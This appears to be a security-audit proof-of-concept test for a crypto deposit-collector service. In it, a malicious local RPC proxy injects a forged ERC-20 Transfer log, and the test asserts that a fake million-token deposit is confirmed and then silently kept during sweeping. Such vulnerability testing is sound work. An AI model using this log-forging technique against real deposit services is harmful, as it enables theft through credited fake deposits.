import assert from 'node:assert/strict'
import { test } from 'node:test'
import { encodeAbiParameters, encodeEventTopics, parseEther } from 'viem'
import { erc20Abi } from '../../src/chain.ts'
import { COLD, CONFIRMATIONS, setup } from '../helpers.ts'
import { startRpcProxy } from './poc-helpers.ts'

test('PoC C-02：恶意/被劫持单一 RPC 注入伪造 Transfer 日志，服务直接确认巨额虚假充值且归集时静默忽略', async (t) => {
  const env = await setup(t)
  const tkn = await env.deploy('TestToken')
  const attacker = env.store.allocateAddress('attacker', env.wallet)

  // 制造一个含真实交易的区块（与 attacker 完全无关），使 #scanBlock 走到 eth_getLogs
  const unrelatedReceipt = await env.send(COLD, 1n)
  const targetBlockHash = unrelatedReceipt.blockHash
  const targetBlockHex = `0x${unrelatedReceipt.blockNumber.toString(16)}`
  const forgedAmount = parseEther('1000000')

  const topics = encodeEventTopics({
    abi: erc20Abi,
    eventName: 'Transfer',
    args: {
      from: '0x0000000000000000000000000000000000001234',
      to: attacker.address,
    },
  })
  const data = encodeAbiParameters([{ type: 'uint256' }], [forgedAmount])

  const maliciousRpcUrl = await startRpcProxy(t, env.config.rpcUrl, (req, res) => {
    if (req.method === 'eth_getLogs' && Array.isArray(req.params)) {
      const filter = req.params[0] as { blockHash?: string } | undefined
      if (filter?.blockHash?.toLowerCase() === targetBlockHash.toLowerCase()) {
        return {
          ...res,
          result: [
            {
              address: tkn,
              topics,
              data,
              blockNumber: targetBlockHex,
              transactionHash: unrelatedReceipt.transactionHash,
              transactionIndex: '0x0',
              blockHash: targetBlockHash,
              logIndex: '0x0',
              removed: false,
            },
          ],
        }
      }
    }
    return res
  })

  await env.mine(CONFIRMATIONS)

  const collector = await env.collector({
    rpcUrl: maliciousRpcUrl,
    tokens: [{ symbol: 'TKN', address: tkn, minSweep: '1' }],
  })

  // 1. 扫块并执行归集流程
  const fresh = await collector.tick()

  // 验证 1：单凭单一 RPC 返回的伪造日志，直接记为 confirmed 充值
  assert.equal(fresh.length, 1)
  const deposits = env.store.deposits('attacker')
  assert.equal(deposits.length, 1)
  assert.equal(deposits[0]!.status, 'confirmed')
  assert.equal(deposits[0]!.amount, forgedAmount)
  assert.equal(deposits[0]!.asset, tkn)

  // 验证 2：链上实际余额为 0，与已入账的 1,000,000 代币完全矛盾
  assert.equal(await env.tokenBalance(tkn, attacker.address), 0n)

  // 验证 3：归集环节读到余额为 0 (< minSweep) 时静默出队，不发交易、不回滚/冻结虚假入账
  assert.equal(env.store.queueSize(), 0)
  assert.equal(env.store.txs().length, 0)
  assert.equal(env.store.deposits('attacker')[0]!.status, 'confirmed')
})
